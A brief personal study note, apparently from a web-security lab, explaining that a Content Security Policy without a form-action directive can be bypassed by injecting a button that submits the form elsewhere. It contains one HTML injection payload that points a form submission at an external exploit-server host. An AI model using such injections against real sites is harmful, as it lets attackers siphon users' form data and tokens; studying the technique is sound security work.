---
tags:
  - web
  - security
---
A bypass for CSP that doesn't specify form-action directive.

Submitting a form isnt blocked by CSP. You can inject your own button during [[Form Injection]].
```js
/my-account?id=wiener&email=foobar@bard"><button+formmethod="get"+formaction%3d"https%3a//exploit-0a4c00260383b97a807b16fc01a50099.exploit-server.net/exploit">Click+me</button> 
```